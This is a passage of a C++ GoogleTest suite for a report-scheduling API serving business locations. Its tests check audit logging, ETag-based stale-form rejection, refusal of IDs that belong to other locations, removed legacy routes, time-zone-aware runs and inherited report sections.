    // One entry for each, with its location.
    for (const auto& [action, id] : {std::pair{"update", changed}, std::pair{"delete", removed}, std::pair{"create", now.at(2).at("id").as_int64()}}) {
        EXPECT_EQ(count(std::format("audit_log WHERE action = 'report_schedule.{}' AND object_id = '{}' AND location_id = {}", action, id, chelsea_)), 1)
            << action;
    }
    EXPECT_EQ(count("audit_log WHERE action IN ('report_schedule.update', 'report_schedule.delete', 'report_settings.update')"), 2);
    EXPECT_EQ(header(saved, "ETag"), etag(report_settings_path(chelsea_), browser_));
}

TEST_F(ReportSchedules, ChangingOnlyTheSectionsLeavesEverySchedule) {
    schedule(chelsea_, "");
    schedule(chelsea_, R"("frequency": "monthly", "month_day": 3)");
    const auto stored = times(chelsea_);
    clock_.advance(5min);
    ASSERT_EQ(save_report_settings(chelsea_, R"({"sections": ["summary", "reviews"]})").status, 200u);
    EXPECT_EQ(times(chelsea_), stored);
    EXPECT_EQ(count("audit_log WHERE action = 'report_settings.update'"), 1);
    EXPECT_EQ(count("audit_log WHERE action IN ('report_schedule.update', 'report_schedule.delete')"), 0);
}

TEST_F(ReportSchedules, AnIdOfAnotherLocationOrSentTwiceIsRefusedAndChangesNothing) {
    const auto mine = schedule(chelsea_, "");
    const auto theirs = schedule(uptown_, "");
    const auto refused = [&](const std::function<void(boost::json::array&)>& change, const std::string& why) {
        const auto before = read(report_settings_path(chelsea_));
        const auto tag = etag(report_settings_path(chelsea_), browser_);
        const auto audited = count("audit_log");
        const auto response = save_schedules(chelsea_, change);
        ASSERT_EQ(response.status, 400u) << response.body;
        EXPECT_EQ(error_code(response), "invalid_request");
        EXPECT_EQ(error_message(response), why);
        EXPECT_EQ(read(report_settings_path(chelsea_)), before);
        EXPECT_EQ(etag(report_settings_path(chelsea_), browser_), tag);
        EXPECT_EQ(count("audit_log"), audited);
    };
    // The other location's schedule, named under this one, beside a change that would otherwise be saved.
    refused(
        [&](boost::json::array& schedules) {
            schedules.at(0).as_object()["time"] = "07:00";
            schedules.push_back(schedule_object(std::format(R"("id": {})", theirs)));
        },
        std::format("Schedule {} is not one of this location's schedules.", theirs));
    // An id nobody has.
    refused([&](boost::json::array& schedules) { schedules.at(0).as_object()["id"] = 999999999; },
            "Schedule 999999999 is not one of this location's schedules.");
    // The same schedule twice.
    refused(
        [&](boost::json::array& schedules) {
            const auto again = schedules.at(0);
            schedules.push_back(again);
        },
            std::format("Schedule {} is sent more than once.", mine));
    EXPECT_EQ(listed_schedule(uptown_, theirs).at("time").as_string(), "09:00");
}

TEST_F(ReportSchedules, ASwitchedOffLocationTakesNoNewScheduleAndKeepsItsOwn) {
    const auto id = schedule(chelsea_, "");
    switch_location(chelsea_, false);
    const auto added = add_schedule(chelsea_, "");
    ASSERT_EQ(added.status, 400u) << added.body;
    EXPECT_EQ(error_message(added), "The location is switched off, so it gets no report.");
    EXPECT_EQ(schedule_count(chelsea_), 1u);
    // A change to the one it has is saved, and so is its removal.
    ASSERT_EQ(change_schedule(chelsea_, id, R"("enabled": false)").status, 200u);
    EXPECT_FALSE(listed_schedule(chelsea_, id).at("enabled").as_bool());
    ASSERT_EQ(remove_schedule(chelsea_, id).status, 200u);
    EXPECT_EQ(schedule_count(chelsea_), 0u);
}

TEST_F(ReportSchedules, TheTagHoldsTheIds) {
    const auto first = schedule(chelsea_, "");
    const auto [read_body, read_tag] = input(chelsea_);
    // Removed and made again with the same members by someone else: equal but for the id.
    ASSERT_EQ(remove_schedule(chelsea_, first).status, 200u);
    const auto second = schedule(chelsea_, "");
    ASSERT_NE(second, first);
    EXPECT_NE(etag(report_settings_path(chelsea_), browser_), read_tag);
    // The form read before is stale: its save would remove a schedule its author never saw.
    auto body = read_body;
    body["schedules"].as_array().at(0) = schedule_object(R"("time": "10:00")");
    EXPECT_EQ(save(chelsea_, body, read_tag).status, 412u);
    EXPECT_FALSE(listed_schedule(chelsea_, second).is_null());
}

TEST_F(ReportSchedules, TheOldRoutesAreGone) {
    const auto id = schedule(chelsea_, "");
    const auto schedules = std::format("{}/schedules", report_settings_path(chelsea_));
    const auto one = std::format("{}/{}", schedules, id);
    for (const auto& response : {get("/api/report-schedules", browser_), post("/api/report-schedules", "{}"), get(schedules, browser_),
                                 post(schedules, boost::json::serialize(schedule_object(""))), get(one, browser_),
                                 put(one, boost::json::serialize(schedule_object(""))), del(one), patch("/api/report-schedules/1", R"({"enabled": false})"),
                                 del("/api/report-schedules/1")}) {
        EXPECT_EQ(response.status, 404u) << response.body;
        EXPECT_EQ(error_code(response), "not_found");
    }
    EXPECT_FALSE(listed_schedule(chelsea_, id).is_null());
}

TEST_F(ReportSchedules, ARunDoesNotMakeAFormStale) {
    const auto id = schedule(chelsea_, "");
    const auto [body, before] = input(chelsea_);
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(listed_schedule(chelsea_, id).at("last_run_on").as_string(), "2026-11-10");
    EXPECT_EQ(etag(report_settings_path(chelsea_), browser_), before);
    auto changed = body;
    changed["schedules"].as_array().at(0).as_object()["time"] = "10:00";
    EXPECT_EQ(save(chelsea_, changed, before).status, 200u);
    EXPECT_EQ(listed_schedule(chelsea_, id).at("last_run_on").as_string(), "2026-11-10") << "a save keeps the engine's last run";
}

TEST_F(ReportSchedules, SchedulesRunInTheirLocationsTimeZone) {
    // The clock: 2026-11-10 12:00 UTC, 07:00 in New York and 21:00 in Tokyo. Each location's schedule runs at 09:00 its time.
    exec(std::format("UPDATE locations SET time_zone = 'Asia/Tokyo' WHERE id = {}", buffet_));
    schedule(chelsea_, "");
    schedule(buffet_, "");
    const auto made = [&](std::int64_t location) {
        return value<std::string>(std::format("SELECT time_zone || ' ' || period_start::text || '..' || period_end::text FROM reports "
                                              "WHERE location_id = {} ORDER BY id DESC LIMIT 1",
                                              location));
    };
    clock_.advance(2h);  // 09:00 in New York
    ASSERT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(made(chelsea_), "America/New_York 2026-11-09..2026-11-09");
    clock_.advance(9h + 59min);  // 08:59 on November 11 in Tokyo
    EXPECT_EQ(await(reporter_->start_due()), 0);
    clock_.advance(1min);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(made(buffet_), "Asia/Tokyo 2026-11-10..2026-11-10");
    EXPECT_EQ(listed_schedule(buffet_, value<std::int64_t>(std::format("SELECT id FROM report_schedules WHERE location_id = {}", buffet_)))
                  .at("last_run_on")
                  .as_string(),
              "2026-11-11");
}

TEST_F(ReportSchedules, AScheduleWithItsOwnSectionsBuildsReportsWithThem) {
    const auto id = schedule(chelsea_, R"("sections": ["reviews", "summary"])");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();
    const auto made = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", id));
    EXPECT_EQ(status(made), "ready");
    EXPECT_EQ(boost::json::serialize(report(made).at("sections")), R"(["reviews","summary"])");
    EXPECT_EQ(boost::json::serialize(data(made).at("sections")), R"(["reviews","summary"])");
}

TEST_F(ReportSchedules, AScheduleWithoutItsOwnSectionsUsesTheLocations) {
    ASSERT_EQ(save_report_settings(chelsea_, R"({"sections": ["visibility", "at_a_glance"]})").status, 200u);
    const auto id = schedule(chelsea_, "");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();
    const auto made = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", id));
    EXPECT_EQ(boost::json::serialize(report(made).at("sections")), R"(["visibility","at_a_glance"])");
    EXPECT_TRUE(listed_schedule(chelsea_, id).at("sections").is_null()) << "the schedule still has none of its own";
}
